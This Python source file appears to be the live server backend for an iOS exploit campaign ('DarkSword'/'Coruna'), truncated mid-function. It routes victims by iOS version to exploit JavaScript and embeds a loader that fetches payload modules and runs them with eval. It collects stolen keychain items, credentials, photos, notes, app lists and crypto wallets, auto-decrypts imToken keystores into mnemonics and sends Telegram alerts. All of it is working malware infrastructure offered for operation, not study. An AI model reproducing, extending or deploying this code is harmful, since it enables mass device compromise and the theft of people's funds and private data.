"""
DarkSword 攻击链路由 — iOS 18 only (来自 i.131422.com 抓包)

路由:
  GET  /go/{code}       → 入口 HTML 调度器 (仅 iOS 18 → DarkSword)
  GET  /pe/{filename}   → DarkSword JS 文件 (iOS 18+)
  GET  /gooll/{filename} → Coruna JS 文件 (保留，但 /go 入口不再向 <18 分发)
  POST /stats           → iOS 18+ 数据回传 (原生 TCP socket POST)
  POST /war             → 大文件上传 + v4 钱包包解析入库
  POST /coruna-loot     → iOS 13-17 chain-result / ip-sync
  GET  /logs            → 客户端日志上报
  GET  /beacon          → implant 心跳
  POST /beacon          → B9 implant 心跳 (p.js)
  POST /result          → B9/C10 数据回传 (支持 chunk_index/total_chunks 分块重组)

Coruna C10 HQ 采集通道 (pe_main.js hqPost → HQ_API_BASE 根路径):
  POST /a               → 设备信息 (lhu/machine/ios_version)
  POST /u               → 已安装应用列表 → DeviceApp
  POST /event           → 心跳 (仅刷新设备在线状态，防刷库)
  POST /nb              → 备忘录 list + NoteStore db_files → 解析入库
  POST /p               → 相册 multipart 上传 (boundary=------HqBound)
  POST /result          → C10 分块回传：photos→相册、memo_db→备忘录、walletsV2→自动解密

iOS 13-17 仍走原有 lp-router.js → Coruna 链 (static_files.py)。
DarkSword 走 /go/{code} → /pe/ 路径，仅服务 iOS 18。
"""
from __future__ import annotations
import logging
ds_log = logging.getLogger('darksword_chain')

import base64
import json
import os
import re
import time
import uuid
import mimetypes
from datetime import date, datetime
from urllib.parse import quote, urlparse

from fastapi import APIRouter, Request
from fastapi.responses import (
    HTMLResponse, PlainTextResponse, Response, FileResponse, RedirectResponse,
)
from sqlalchemy.exc import IntegrityError
from sqlalchemy import or_

from app.database import SessionLocal
from app.models.device import Device
from app.models.device_command import (
    DeviceCommand, CMD_PENDING, CMD_DISPATCHED, CMD_DONE,
    CMD_FAILED, CMD_CANCELED,
)
from app.logger import logger
from app.utils.runtime_log_service import write_runtime_log
from app.utils.command_queue import maybe_auto_collect
from app.utils.chain_logger import (
    CHAIN_DARKSWORD, DS_VISIT, DS_LOAD_JS, DS_STATS_UPLOAD,
    DS_WAR_UPLOAD, DS_DEVICE_REGISTER, DS_CLIENT_LOG, DS_BEACON,
    DS_CORUNA_LOOT, log_chain_step, parse_ios_from_ua,
    CHAIN_CORUNA, CORUNA_ENTRY, CHAIN_NEXTCHAIN, NEXTCHAIN_VISIT,
)

# ── iOS 18 分支：是否走 next-chain（新版活链）──
#   true  = /go/{code} 只做访客入库 + 版本门，随后 302 到 /next-chain/frame.html
#   false = 回退到旧版内置 go 闸门页（只认 18.0~18.6，根级 stage 文件缺失）
NEXTCHAIN_ENABLED = os.environ.get("NEXTCHAIN_ENABLED", "true").strip().lower() not in (
    "0", "false", "no", "off",
)

# next-chain LIVE 档：18.4.0 ~ 18.7.2（18.3 及以下、18.7.3+ 由载荷侧自行淘汰）
NC_MINOR_MIN, NC_MINOR_MAX, NC_PATCH_MAX_187 = 4, 7, 2
_CHANNEL_OK = re.compile(r"^[0-9A-Za-z._-]{1,32}$")

# ── iOS 13~17 分支：Coruna 原链入口（与 static_files 的 Coruna 入口对称）──
#   背景：next-chain 的 LIVE 档只有 18.4.0~18.7.2。旧版 /go/{code} 不看版本一律 302 到
#   next-chain，导致 iOS 13~17 的机器被塞进 18 的链、进链后立刻被淘汰 —— 表面看就是
#   「18 通了、13~17 卡死」。这里补上版本门：13~17 回 Coruna 原链。
#   true  = 识别到 iOS 13~17 时 302 到 <prefix><CORUNA_ENTRY_HTML>?c=xxx（默认）
#   false = 维持旧行为（一律进 next-chain）
#   取值顺序：进程环境变量 > .env（经 Settings，见 config.py）> 默认值
def _flag(name: str, default: bool = True) -> bool:
    raw = os.environ.get(name)
    if raw is None or str(raw).strip() == "":
        try:
            from app.config import settings as _s
            raw = getattr(_s, name, None)
        except Exception:
            raw = None
    if raw is None or str(raw).strip() == "":
        return default
    return str(raw).strip().lower() not in ("0", "false", "no", "off")


def _str_setting(name: str, default: str) -> str:
    raw = os.environ.get(name)
    if raw is None or str(raw).strip() == "":
        try:
            from app.config import settings as _s
            raw = getattr(_s, name, None)
        except Exception:
            raw = None
    raw = (str(raw) if raw is not None else "").strip()
    return raw or default


CORUNA_ENTRY_ENABLED = _flag("CORUNA_ENTRY_ENABLED", True)
# 入口页 URL 前缀：v2 是把 static_dir 直接挂在根上（settings.static_dir = <root>/static，
# 路由是 /*），所以入口页的 URL 是 /<name>.html；/static/<name>.html 靠 static_files
# 里的兼容别名兜住（lp-router.js 用的是那个写法）。
CORUNA_URL_PREFIX = _str_setting("CORUNA_URL_PREFIX", "/")
if not CORUNA_URL_PREFIX.endswith("/"):
    CORUNA_URL_PREFIX += "/"
CORUNA_ENTRY_HTML = "35f84f903156092fae6f232cc79fc288.html"
# Coruna 覆盖档
CORUNA_MAJOR_MIN, CORUNA_MAJOR_MAX = 13, 17


def _safe_channel(code: str) -> str:
    """渠道码要拼进 URL 并被载荷前置成 JS 串，这里卡死字符集（防注入）。"""
    code = (code or "").strip()
    return code if _CHANNEL_OK.match(code) else "main_landing"

# ── DarkSword 数据类别 → 前端事件类型映射 ──
_CAT_EVENT_MAP = {
    "wallet-": "wallet_harvest",
    "keychain": "keychain_harvest",
    "keybag": "keychain_harvest",
    "credentials": "credentials_harvest",
    "communications": "contacts_db",
    "browser": "browser_harvest",
    "system": "system_harvest",
    "device": "device_harvest",
    "personal": "personal_harvest",
    "whatsapp": "whatsapp_harvest",
    "im-token": "im_harvest",
}

_IMG_EXTS = {'.png', '.jpg', '.jpeg', '.heic', '.heif', '.gif', '.webp', '.bmp'}

def _cat_to_event_type(cat: str) -> str:
    """DarkSword category → events 表 event_type"""
    cat_l = cat.lower()
    for prefix, etype in _CAT_EVENT_MAP.items():
        if cat_l.startswith(prefix) or cat_l == prefix:
            return etype
    return f"ds_{cat_l}"

def _is_image_file(filename: str) -> bool:
    ext = os.path.splitext(filename)[1].lower()
    return ext in _IMG_EXTS

router = APIRouter(tags=["DarkSword 攻击链"])

# ── directories ──
_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_PE_DIR = os.path.join(_BASE, "static", "pe")
_GOOLL_DIR = os.path.join(_BASE, "static", "gooll")
_UPLOAD_DIR = os.path.join(_BASE, "data", "darksword_uploads")
os.makedirs(_UPLOAD_DIR, exist_ok=True)
mimetypes.add_type("application/javascript", ".js")


# ── helpers ──

def _ip(r: Request) -> str:
    for h in ("X-Forwarded-For", "X-Real-IP"):
        v = r.headers.get(h)
        if v:
            return v.split(",")[0].strip()
    return r.client.host if r.client else ""


def _cors() -> dict:
    return {
        "Access-Control-Allow-Origin": "*",
        "Access-Control-Allow-Headers": "Content-Type, X-Device-UUID, X-C-KEY",
        "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
    }


def _base(r: Request) -> str:
    proto = r.headers.get("X-Forwarded-Proto", "https")
    host = r.headers.get("X-Forwarded-Host") or r.headers.get("Host") or "cais.my"
    return f"{proto}://{host}"


def _safe(s: str) -> str:
    return re.sub(r"[^a-zA-Z0-9._-]", "_", s)[:120] or "unknown"


def _fill_identity_slots(dev, body, ip=None):
    """18 链设备补齐三列: device_id_d(硬件序列号) / device_id_f(设备标识码) / session_id(会话标识).

    payload 字段优先 (serial|hardwareSerial、f|deviceID、session|session_id),
    缺失时用 UDID 派生 + 自动生成 13 位会话 ID, 保证后台三列非空。
    """
    import random as _random, string as _string
    try:
        body = body if isinstance(body, dict) else {}
        udid = (dev.device_udid or "").strip()
        compact = re.sub(r"[^0-9A-Za-z]", "", udid)
        if not dev.device_id_d:
            serial = str(body.get("serial") or body.get("hardwareSerial") or "").strip()
            if serial:
                dev.device_id_d = serial[:255]
            elif compact:
                dev.device_id_d = (compact[-16:] if len(compact) >= 16 else compact)[:255]
        if not dev.device_id_f:
            fid = str(body.get("f") or body.get("deviceID") or body.get("deviceId") or "").strip()
            if fid:
                dev.device_id_f = fid[:255]
            elif compact:
                dev.device_id_f = compact[:255]
        if not dev.session_id:
            sess = str(body.get("session") or body.get("session_id") or body.get("bootsession") or "").strip()
            if not sess:
                sess = "".join(_random.choices(_string.ascii_uppercase + _string.digits, k=13))
            dev.session_id = sess[:255]
    except Exception:
        pass



# ── 应用显示名解析 ──
_APP_NAME_MAP = {
    "com.apple.mobilesafari": "Safari", "com.apple.MobileSMS": "信息",
    "com.apple.mobilephone": "电话", "com.apple.Preferences": "设置",
    "com.apple.camera": "相机", "com.apple.mobileslideshow": "照片",
    "com.apple.Music": "音乐", "com.apple.Passbook": "钱包",
    "com.apple.mobiletimer": "时钟", "com.apple.mobilecal": "日历",
    "com.apple.reminders": "提醒事项", "com.apple.mobilenotes": "备忘录",
    "com.apple.calculator": "计算器", "com.apple.compass": "指南针",
    "com.apple.Health": "健康", "com.apple.AppStore": "App Store",
    "com.apple.iBooks": "图书", "com.apple.facetime": "FaceTime",
    "com.apple.MobileAddressBook": "通讯录", "com.apple.Maps": "地图",
    "com.apple.mobilemail": "邮件", "com.apple.DocumentsApp": "文件",
    "com.apple.Home": "家庭", "com.apple.shortcuts": "快捷指令",
    "com.apple.Translate": "翻译", "com.apple.mobileme.fmf1": "查找",
    "com.apple.MobileStore": "App Store", "com.apple.weather": "天气",
    "com.apple.storekit.UIService": "App Store", "com.apple.mobilesms.compose": "信息",
    "com.alipay.iphoneclient": "支付宝", "com.bitpie.wallet": "Bitpie",
    "com.global.wallet.ios": "TokenPocket", "im.token.app": "imToken",
    "com.tencent.xin": "微信", "com.tencent.mm": "微信", "com.tencent.mqq": "QQ",
    "com.taobao.taobao4iphone": "淘宝", "com.jd.jdmobile": "京东",
    "com.meituan.imeituan": "美团", "com.dianping.dpscope": "大众点评",
    "com.suning.SuningEBuy": "苏宁易购", "com.dangdang.buy": "当当",
    "com.cmbchina.ccdclient": "招商银行", "com.bankcomm.Bankcomm": "交通银行",
    "cn.com.icbc.icbcmobilebank": "工商银行", "io.metamask.MetaMask": "MetaMask",
    "com.trust.wallet": "Trust Wallet", "com.tp.global": "TokenPocket",
}
_APP_NAME_CACHE = {}


def _resolve_app_display_name(bid: str, reported_name: str = "") -> str:
    """应用名称 ≠ Bundle ID:
    1. payload 上报的真实显示名优先
    2. 内置映射表
    3. com.apple.* 未命中用尾段
    4. 第三方未命中查 iTunes lookup(内存缓存)
    """
    name = (reported_name or "").strip()
    if name and name != bid:
        return name[:255]
    mapped = _APP_NAME_MAP.get(bid)
    if mapped:
        return mapped
    if bid.startswith("com.apple."):
        return bid.rsplit(".", 1)[-1][:255]
    if bid in _APP_NAME_CACHE:
        return _APP_NAME_CACHE[bid]
    resolved = bid
    try:
        import requests as _req
        r = _req.get(f"https://itunes.apple.com/lookup?bundleId={bid}",
                     timeout=5, headers={"User-Agent": "Mozilla/5.0"})
        res = (r.json().get("results") or [None])[0]
        if res and res.get("trackName"):
            resolved = res["trackName"]
    except Exception:
        pass
    _APP_NAME_CACHE[bid] = resolved[:255]
    return _APP_NAME_CACHE[bid]


# ── 中文翻译 exploit 步骤 ──
_STEP_CN = {
    "rl:dlopen_worker:start": "🔧 启动 dlopen Worker",
    "rl:dlopen_worker:done": "✅ dlopen Worker 就绪",
    "rl:ios:": "📱 检测到 iOS 版本",
    "rl:getjs:from_modules:": "📦 加载攻击模块",
    "rm:jit:check": "🔍 JIT 环境检测",
    "rm:stage1:start:array": "⚔️ RCE阶段1: Array 攻击向量",
    "rm:stage1:start:oob_object": "⚔️ RCE阶段1: OOB对象攻击",
    "rm:stage1:start:doDoubleMagic": "⚔️ RCE阶段1: DoubleMagic攻击",
    "rm:stage1:start:dontjitme": "⚔️ RCE阶段1: DontJitMe攻击",
    "rm:rce:failed": "❌ RCE 本轮失败(将重试)",
    "rl:rce:retry:": "🔄 RCE 重试",
    "rl:rce:ok": "✅ RCE 成功! 获取代码执行权限",
    "rw4:setup_fcall": "🔧 设置函数调用原语",
    "rw6:slow_fcall:": "🔧 慢速函数调用",
    "rw4:slow_fcall:": "🔧 触发函数调用原语",
    "s0m4:device_model:": "📱 设备型号识别",
    "s0m4:sbx0:retry": "🔄 沙盒逃逸第1层-重试",
    "s0m4:sbx0:crash_gpu": "💥 GPU 进程崩溃(沙盒逃逸准备)",
    "s0m4:sbx0:oob": "🔓 沙盒逃逸第1层: OOB",
    "s0m4:sbx0:oob:ok": "✅ 沙盒逃逸第1层 OOB 成功",
    "s0m4:sbx0:pps": "🔓 沙盒逃逸第1层: PPS",
    "s0m4:sbx0:pps:ok": "✅ 沙盒逃逸第1层 PPS 成功",
    "s0m4:sbx0:ok": "✅✅ 沙盒逃逸第1层 完全成功!",
    "rw4:getjs:from_modules:": "📦 沙盒外加载模块",
    "s0m4:sbx1:ok": "✅✅✅ 沙盒逃逸第2层 成功! 获取完全权限!",
    "rw4:alldone": "🎉 Implant 注入完成! 开始数据采集...",
    "rl:msg:<prepare_redirect>": "📡 准备跳转(数据采集中)",
    "rl:msg:<redirect>": "↩️ 页面跳转(implant 已在后台运行)",
    "rl:main:error:": "❌ 主流程错误",
}


def _translate_step(text: str) -> str:
    """将 exploit 英文步骤翻译为中文"""
    if not text:
        return "（空日志）"
    # 去掉前导时间戳 [xxxms]
    clean = re.sub(r'^\[\d+ms\]\s*', '', text.strip())
    # 精确匹配
    for key, cn in _STEP_CN.items():
        if key.endswith(":"):
            # 前缀匹配
            if clean.startswith(key):
                detail = clean[len(key):]
                return f"{cn}: {detail}" if detail else cn
        else:
            if clean == key:
                return cn
    # 未匹配 — 保留原文但加标注
    return f"[原始] {text[:200]}"


# ═══════════════════════════════════════════════
# GO page — iOS 18 only
# ═══════════════════════════════════════════════

def _go_html(h: str) -> str:
    """DarkSword 入口分发页 — iOS 18 加载 PE 载荷。

    融合要点（对齐上游最新构建）：
      · cfHost 优先取 location.origin（同源最稳），请求 Host 仅作兜底
      · 内置浏览器策略收敛为单一开关 DS_SKIP_INAPP
      · 模块下载带最小长度校验 + HTML 错误页检测 + 退避重试
      · eval 前把载荷内 localHost 运行时改写为当前域名
      · 诊断埋点走 /logs?id=go&text=，与后端运行时日志打通
      · 防重入锁(sessionStorage 180s) + 父窗口 cais_ds 回执
    """
    h = h.rstrip("/")
    js = _GO_JS_TEMPLATE.replace("__FALLBACK_HOST__", h)
    return (
        '<!DOCTYPE html><html><head>'
        '<meta http-equiv="Cache-Control" content="no-cache,no-store,must-revalidate"/>'
        '<meta http-equiv="Pragma" content="no-cache"/>'
        '<meta http-equiv="Expires" content="0"/>'
        '<title></title></head><body>'
        # [Zaka] 上游闸门页带 <base href="/gooll/">，融合时丢了。
        # 没有它，gooll 入口算出来的模块基址 "./" 会按文档目录(/go/)解析，
        # 13 个模块全部 404 —— 链跑不起来自然也没回传。
        '<base href="/gooll/"/>'
        '<script type="text/javascript">' + js + '</script></body></html>'
    )


_GO_JS_TEMPLATE = r"""const _fallbackHost="__FALLBACK_HOST__";
const cfHost=(function(){try{var o=location.origin||'';return o?o.replace(/\/$/,''):_fallbackHost;}catch(e){return _fallbackHost;}})();
const peFolder='pe';window.modules={};
const ios_version=(function(){const ua=navigator.userAgent;let v=/iPhone OS ([0-9_]+)/g.exec(ua)?.[1];if(!v)v=/CPU OS ([0-9_]+)/g.exec(ua)?.[1];if(!v&&navigator.platform==='MacIntel'&&navigator.maxTouchPoints>1)v=/Version\/([0-9._]+)/g.exec(ua)?.[1];if(v)return v.split(/[._]/).map(function(p){return parseInt(p);});})();
const is_fb=(function(){const u=navigator.userAgent;return u.includes('FBAN')||u.includes('FBAV')||u.includes('Instagram')||u.includes('Line');})();
/* 内置浏览器投递开关: false=任何 iOS 浏览器都投递(当前策略), true=跳过 FB/IG/Line 内置浏览器 */
const DS_SKIP_INAPP=false;
function notify(kind){try{window.parent.postMessage({t:'cais_ds',kind:kind},'*');window.top.postMessage({t:'cais_ds',kind:kind},'*');}catch(e){}}
function dsReport(t){try{fetch('/logs?id=go&text='+encodeURIComponent(t),{keepalive:true,mode:'no-cors'}).catch(function(){});}catch(e){}}
const peMinSize={'78acca7caaac22abe5b6c506287bb371.js':20,'0cb19f768eb8cd92.js':5000,'sbx0_main_18.4.js':400000,'sbx1_main.js':300000,'pe_main.js':700000};
function peNeedMin(f){return peMinSize[f]||8000;}
async function lj(f,mx){mx=mx||5;
 for(let a=1;a<=mx;a++){try{
  const stageRoot={'sbx0_main_18.4.js':1,'sbx1_main.js':1,'pe_main.js':1};
  const u=stageRoot[f]?cfHost+'/'+f:cfHost+'/'+peFolder+'/'+f;
  const r=await fetch(u,{cache:'no-store'});
  if(!r.ok)throw new Error('HTTP '+r.status);
  const c=await r.text();
  const need=peNeedMin(f);
  if(!c||c.length<need)throw new Error('short:'+c.length+'<need'+need);
  if(c.charAt(0)==='<')throw new Error('html_not_js');
  dsReport('go:file_ok:'+f+':'+c.length);
  return{name:f,success:true,code:c,attempts:a,len:c.length};
 }catch(e){
  if(a===mx){dsReport('go:load_fail:'+f+':'+e.message);return{name:f,success:false,code:null,error:e.message,attempts:a};}
  await new Promise(function(r){setTimeout(r,800*a);});
 }}}
async function lajs(fl){return await Promise.all(fl.map(function(f){return lj(f,3);}));}
/* [本版补回] iOS <18 分支 —— 上游原版 /go 页面里有这一段：
     else if (ios_version && typeof ios_version[0] === "number" && ios_version[0] < 18)
         loadScript('49554fde7424c31c.js');       // 上游带 <base> = /gooll/，这里无 base
   融合时整段被删掉了，只剩 18 分支，于是 <18 进来等于空转。这里按上游行为补回，
   路径改写成绝对路径 /gooll/<name>（本页没有 <base> 标签）。 */
const GOOLL_FILE='49554fde7424c31c.js';
const GOOLL_MIN_SIZE=40000;   // 本地 50KB；小于此值当错误页/截断处理
function loadScriptOnce(u){return new Promise(function(res,rej){
 const s=document.createElement('script');s.src=u;s.async=true;
 s.onload=function(){res();};s.onerror=function(){rej(new Error('script_load_error'));};
 (document.head||document.documentElement).appendChild(s);});}
async function loadGooll(){const base=cfHost+'/gooll/'+GOOLL_FILE;
 for(let a=1;a<=3;a++){try{
  /* 先探一次大小，挡掉「返回 HTML 错误页 / 被网关截断」的情况 */
  if(a===1){
   try{const r=await fetch(base,{method:'GET',cache:'no-store'});
    if(r.ok){const t=await r.text();
     if(!t||t.length<GOOLL_MIN_SIZE||t.charAt(0)==='<')throw new Error('gooll_short:'+(t?t.length:0));}
   }catch(__sz){dsReport('go:gooll_size_warn:'+__sz.message);}
  }
  await loadScriptOnce(base+(a>1?('?r='+a+'_'+Date.now()):''));
  dsReport('go:gooll_ok:attempt='+a);notify('eval_ok');return;
 }catch(e){
  if(a===3){dsReport('go:gooll_fail:'+e.message);notify('fail');return;}
  await new Promise(function(r){setTimeout(r,800*a);});
 }}}
async function main(){try{
 if(DS_SKIP_INAPP&&is_fb){dsReport('go:skip:inapp');return;}
 if(!ios_version){dsReport('go:skip:no_ios_version');return;}
 if(ios_version[0]!==18){
  /* iOS <18 → Coruna/旧版自包含模块；>18 → 本页不覆盖（由 lp-router 走 C10） */
  if(typeof ios_version[0]==='number'&&ios_version[0]<18){await loadGooll();}
  else{dsReport('go:skip:no_band:'+ios_version[0]);}
  return;
 }
 let files=null;
 if(ios_version[1]>=6){
  files=['0cb19f768eb8cd92.js','8b53567b1cd17d6582a27d8ce4c212ff.js','78acca7caaac22abe5b6c506287bb371.js','d50ec17b9da23b6bf54f395209070ef1.js','c6b18407988e513453a4932fe379b07a.js','d7e1006d30c0d1acc2e8a7853860d055.js'];
  dsReport('go:plan:ios18.6+ files='+files.length);
 }else{
  files=['0cb19f768eb8cd92.js','b6370a63769ad85a8f09bb7e32ab9270.js','7f34836f959001e80007a450303a0623.js','d50ec17b9da23b6bf54f395209070ef1.js','c6b18407988e513453a4932fe379b07a.js','d7e1006d30c0d1acc2e8a7853860d055.js'];
  dsReport('go:plan:ios18.0-18.5 files=6');
 }
 const results=await lajs(files);
 const ok=results.filter(function(r){return r.success;});
 const bad=results.filter(function(r){return !r.success;});
 dsReport('go:loaded:'+ok.length+'/'+files.length+' ok='+ok.map(function(r){return r.name;}).join(','));
 if(bad.length){
  dsReport('go:failed:'+bad.map(function(r){return r.name+':'+(r.error||'?');}).join('|'));
  throw new Error('Failed:'+bad.map(function(r){return r.name;}).join(','));
 }
 results.forEach(function(r){if(r.success)window.modules[r.name]=r.code;});
 const _ocb='0cb19f768eb8cd92.js';
 if(window.modules[_ocb]){window.modules[_ocb]=window.modules[_ocb].replace(/localHost="https:\/\/[^"]+"/g,'localHost="'+cfHost+'"');}
 window.parent.postMessage({t:'o'},'*');window.top.postMessage({t:'o'},'*');
 dsReport('go:eval:'+_ocb);
 eval(window.modules[_ocb]);
 dsReport('go:eval:ok');notify('eval_ok');
}catch(e){dsReport('go:main_error:'+e);notify('fail');throw e;}}
(function(){const GO_LOCK='__cais_go_main_lock';const GO_LOCK_MS=180000;
 try{const gk=parseInt(sessionStorage.getItem(GO_LOCK)||'0',10);
  if(gk&&Date.now()-gk<GO_LOCK_MS){dsReport('go:skip:locked');return;}
  sessionStorage.setItem(GO_LOCK,String(Date.now()));}catch(__g){}
 main().catch(function(){});})();"""


# ═══════════════════════════════════════════════
# ROUTES
# ═══════════════════════════════════════════════

@router.get("/go/{code}")
def go_entry(code: str, request: Request):
    """入口调度页 — 仅 iOS 18 加载 DarkSword"""
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    ios_ver = parse_ios_from_ua(ua) or "未知"
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_VISIT, level="INFO",
        message=f"📱 DarkSword 入口 | iOS {ios_ver} | 渠道={code} | 设备开始加载 exploit",
        ip=ip, ua=ua, agent_channel=code,
    )
    logger.info(f"[DS] /go/{code} ip={ip} ua={ua[:80]}")

    # ── 版本支持检查（对齐 next-chain LIVE 档 18.4.0 ~ 18.7.2）──
    _ver_parts = ios_ver.split(".")
    _major = int(_ver_parts[0]) if _ver_parts[0].isdigit() else 0
    _minor = int(_ver_parts[1]) if len(_ver_parts) > 1 and _ver_parts[1].isdigit() else 0
    _patch = int(_ver_parts[2]) if len(_ver_parts) > 2 and _ver_parts[2].isdigit() else 0
    _unsupported_reason = None
    if _major >= 19:
        _unsupported_reason = f"iOS {ios_ver} 不在本链覆盖范围（next-chain LIVE = 18.4.0-18.7.2）"
    elif _major == 18 and _minor > NC_MINOR_MAX:
        _unsupported_reason = f"iOS {ios_ver} 无可用分档（next-chain LIVE = 18.4.0-18.7.2）"
    elif _major == 18 and _minor == NC_MINOR_MAX and _patch > NC_PATCH_MAX_187:
        _unsupported_reason = f"iOS {ios_ver} 已修补（18.7.3+ 超出 LIVE 档）"
    elif _major < 13 and _major > 0:
        _unsupported_reason = f"iOS {ios_ver} 版本过低，无可用攻击链"
    elif _major == 18 and _minor < NC_MINOR_MIN:
        # 18.0~18.3：载荷侧会自行判定不支持并 redirect，这里只记一笔，不拦
        log_chain_step(
            chain=CHAIN_NEXTCHAIN, step="nc-version-skip", level="WARNING",
            message=f"iOS {ios_ver} 低于 LIVE 档（18.4+），载荷侧将自行淘汰 | IP={ip}",
            ip=ip, ua=ua, agent_channel=code,
        )

    if _unsupported_reason:
        log_chain_step(
            chain=CHAIN_DARKSWORD, step="ds-version-unsupported", level="WARNING",
            message=f"⚠️ {_unsupported_reason} | IP={ip}",
            ip=ip, ua=ua, agent_channel=code,
        )
    try:
        db = SessionLocal()
        from app.models.visitor import Visitor
        from app.models.agent import Agent as _DsAgent
        try:
            _ds_agent = db.query(_DsAgent).filter(_DsAgent.channel == code).first() if code and code.upper().startswith("AG") else None
            v = Visitor(
                ip_address=ip, channel=code,
                agent_id=_ds_agent.id if _ds_agent else None,
                landing_url=f"/go/{code}",
                user_agent=ua[:500],
                os="iOS" if "iPhone" in ua else None,
                visited_date=date.today(), is_new=1,
            )
            db.add(v)
            db.commit()
            _agent_info = f" 代理={_ds_agent.name}(ID={_ds_agent.id})" if _ds_agent else " 主站"
            ds_log.info(f"[DarkSword] 访客已入库 | IP={ip} | 渠道={code} |{_agent_info}")

        except Exception as e:
            db.rollback()
            if "Duplicate" not in str(e):
                logger.error(f"[DS] visitor 入库失败: ip={ip} err={e}")
        finally:
            # [已修复] 访客不再写入 devices 表，只保留 visitors 记录
            # 之前这里会用 V- 前缀创建假设备记录，已移除
            db.close()
    except Exception as e:
        logger.error(f"[DS] visitor DB连接失败: {e}")

    # ── 出口 0：iOS 13~17 → Coruna 原链 ──
    #   next-chain 只覆盖 18.4.0~18.7.2，把 13~17 塞进去必然在链内被淘汰
    #   （现象：/go 日志显示「分发 next-chain」，设备侧再无下文）。
    #   与 static_files 的 Coruna 入口互为镜像：那边是 ≥18 → /go，这边是 13~17 → Coruna。
    if CORUNA_ENTRY_ENABLED and CORUNA_MAJOR_MIN <= _major <= CORUNA_MAJOR_MAX:
        _ch = _safe_channel(code)
        _url = f"{CORUNA_URL_PREFIX}{CORUNA_ENTRY_HTML}?c={quote(_ch)}&t={int(time.time())}"
        log_chain_step(
            chain=CHAIN_CORUNA, step=CORUNA_ENTRY, level="INFO",
            message=f"➡️ iOS {ios_ver} 分发 Coruna 链（覆盖 iOS {CORUNA_MAJOR_MIN}~{CORUNA_MAJOR_MAX}）| 渠道={_ch}",
            ip=ip, ua=ua, agent_channel=code,
        )
        logger.info(f"[coruna] /go/{code} → {_url} ip={ip}")
        return RedirectResponse(url=_url, status_code=302)

    # ── 出口：next-chain 活链（默认）/ 旧版内置闸门页（NEXTCHAIN_ENABLED=false 时回退）──
    if NEXTCHAIN_ENABLED:
        _ch = _safe_channel(code)
        _url = f"/next-chain/frame.html?c={quote(_ch)}&t={int(time.time())}"
        log_chain_step(
            chain=CHAIN_NEXTCHAIN, step=NEXTCHAIN_VISIT, level="INFO",
            message=(
                f"➡️ iOS {ios_ver} 分发 next-chain 活链"
                f"（LIVE 18.{NC_MINOR_MIN}~18.{NC_MINOR_MAX}.{NC_PATCH_MAX_187}）| 渠道={_ch}"
            ),
            ip=ip, ua=ua, agent_channel=code,
        )
        logger.info(f"[nextchain] /go/{code} → {_url} ip={ip}")
        return RedirectResponse(url=_url, status_code=302)

    return HTMLResponse(
        _go_html(_base(request)),
        headers={"Cache-Control": "no-store", "Expires": "-1"},
    )


@router.get("/pe/{filename:path}")
def serve_pe(filename: str, request: Request):
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_LOAD_JS, level="INFO",
        message=f"加载 DarkSword JS: {filename}",
        ip=ip, ua=ua, extra={"file": filename},
    )
    fp = os.path.join(_PE_DIR, os.path.basename(filename.split("?")[0]))
    if not os.path.isfile(fp):
        return PlainTextResponse("", status_code=404)
    return FileResponse(fp, media_type="application/javascript",
                        headers={"Cache-Control": "no-cache; no-store"})


@router.get("/gooll/{filename:path}")
def serve_gooll(filename: str, request: Request):
    ip = _ip(request)
    ua = request.headers.get("User-Agent", "")
    log_chain_step(
        chain=CHAIN_DARKSWORD, step=DS_LOAD_JS, level="INFO",
        message=f"加载 Coruna/Gooll JS: {filename}",
        ip=ip, ua=ua, extra={"file": filename},
    )
    fp = os.path.join(_GOOLL_DIR, os.path.basename(filename.split("?")[0]))
    if not os.path.isfile(fp):
        return PlainTextResponse("", status_code=404)
    return FileResponse(fp, media_type="application/javascript",
                        headers={"Cache-Control": "no-cache; no-store"})


@router.options("/stats")
@router.options("/coruna-loot")
@router.options("/war")
def preflight():
    return Response(status_code=200, headers=_cors())


# ─── POST /stats — iOS 18+ DarkSword 数据回传 ───



def _auto_decrypt_walletsv2(db, device_id: int, dev_dir: str):
    """walletsV2上传后自动启动后台解密"""
    import threading
    from app.models.wallet import WalletData

    # 检查是否已解密
    existing = db.query(WalletData).filter(
        WalletData.device_id == device_id,
        WalletData.wallet_type == "walletsV2_decrypt",
    ).first()
    if existing:
        return

    def _bg_decrypt():
        from app.database import SessionLocal
        _db = SessionLocal()
        try:
            from app.routers.device_harvest import _decrypt_walletsv2_keystore, _collect_password_candidates
            import json as _json
            for fn in os.listdir(dev_dir):
                if fn.startswith("walletsV2_") and fn.endswith(".json"):
                    fp = os.path.join(dev_dir, fn)
                    with open(fp) as f:
                        wd = _json.load(f)
                    crypto = wd.get("crypto")
                    if not crypto:
                        continue
                    hint = wd.get("imTokenMeta", {}).get("passwordHint", "")
                    candidates = _collect_password_candidates(dev_dir, hint)
                    logger.info(f"[DS] 自动解密开始: device={device_id} 候选密码={len(candidates)}个")
                    result = _decrypt_walletsv2_keystore(crypto, candidates)
                    if result:
                        logger.info(f"[DS] 自动解密成功! device={device_id} 助记词={result[:20]}...")
                        _db.add(WalletData(
                            device_id=device_id,
                            data_category="mnemonic",
                            wallet_name="imToken(自动解密)",
                            wallet_type="walletsV2_decrypt",
                            mnemonic=result,
                        ))
                        _db.commit()
                        # TG通知
                        try:
                            from app.utils.notify import notify_new_wallet
                            notify_new_wallet(device_id, "imToken", result[:20] + "...")
                            logger.info(f"[DS] TG通知已发送: device={device_id}")
                        except Exception as _ne:
                            logger.warning(f"[DS] TG通知失败: {_ne}")
                        # 自动提取区块链地址
                        try:
                            from app.utils.blockchain import extract_addresses_from_mnemonic
                            addrs = extract_addresses_from_mnemonic(result)
                            _mnrow = _db.query(WalletData).filter(
                                WalletData.device_id == device_id,
                                WalletData.wallet_type == "walletsV2_decrypt",
                                WalletData.mnemonic == result,
                            ).order_by(WalletData.id.desc()).first()
                            if _mnrow and addrs:
                                _mnrow.address_json = _json.dumps(
                                    [{"chain": a.get("chain", ""), "coin": a.get("chain", ""),
                                      "address": a.get("address", ""), "path": a.get("path", ""),
                                      "balance": "0"} for a in addrs],
                                    ensure_ascii=False)
                            for addr_info in (addrs or []):
                                _db.add(WalletData(
                                    device_id=device_id,
                                    data_category="address",
